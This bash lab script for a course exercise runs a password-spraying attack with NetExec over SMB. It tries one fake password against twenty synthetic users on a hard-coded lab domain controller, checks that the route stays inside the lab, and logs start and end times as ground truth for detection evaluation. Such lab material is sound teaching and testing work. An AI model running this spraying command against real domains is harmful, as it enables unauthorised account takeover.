#!/usr/bin/env bash
# CNC 411 lab - Password Spraying (MITRE T1110.003). Run on the Kali VM only.
# Usage: bash spray.sh RUN-2026-001
# Tries ONE password against every synthetic lab user, and records the start
# and end time as ground truth for the evaluation.
set -euo pipefail

TARGET="192.168.88.10"      # hard-coded: DC01 is the only allowed target
DOMAIN="lab.local"
PASSWORD='CHANGE-ME-spray'      # fake password, defined in setup-ad-users.ps1
RUN_ID="${1:-RUN-2026-001}"

if [[ ! "$RUN_ID" =~ ^RUN-[0-9]{4}-[0-9]{3}$ ]]; then
    echo "Run ID must look like RUN-2026-001" >&2
    exit 1
fi

TOOL="$(command -v nxc || command -v netexec || true)"
if [[ -z "$TOOL" ]]; then
    echo "NetExec is missing. Install it with: sudo apt install -y netexec" >&2
    exit 1
fi

# Refuse to run if the target would be reached through a router.
ROUTE="$(ip -4 route get "$TARGET")"
# Only two ways are allowed: directly, or through the lab firewall.
if [[ "$ROUTE" == *" via "* && "$ROUTE" != *" via 192.168.116.5 "* ]]; then
    echo "DC01 is not on this VM's local lab network. Stopping." >&2
    exit 1
fi
SOURCE_IP="$(sed -n 's/.* src \([0-9.]*\).*/\1/p' <<< "$ROUTE")"

OUT="$HOME/lab-runs"
mkdir -p "$OUT"
USERS="$OUT/users.txt"
cat > "$USERS" <<'EOF'
youssef.nabil
salma.hany
karim.fathy
nour.ashraf
tarek.magdy
hana.wael
mostafa.reda
dina.khaled
amr.sayed
omar.adel
laila.hossam
sherif.gamal
yara.tamer
hassan.ali
rana.ehab
fady.george
mona.samir
mariam.emad
ziad.mahmoud
farah.ayman
EOF

START="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "[$RUN_ID] $SOURCE_IP -> $TARGET, started $START"

"$TOOL" smb "$TARGET" -d "$DOMAIN" -u "$USERS" -p "$PASSWORD" --continue-on-success \
    | tee "$OUT/$RUN_ID.log"

END="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
TRUTH="$OUT/ground_truth.csv"
[[ -f "$TRUTH" ]] || echo "exercise_run_id,mitre_technique_id,source_ip,target,start_utc,end_utc" > "$TRUTH"
echo "$RUN_ID,T1110.003,$SOURCE_IP,$TARGET,$START,$END" >> "$TRUTH"
echo "[$RUN_ID] finished $END. Ground truth saved in $TRUTH"
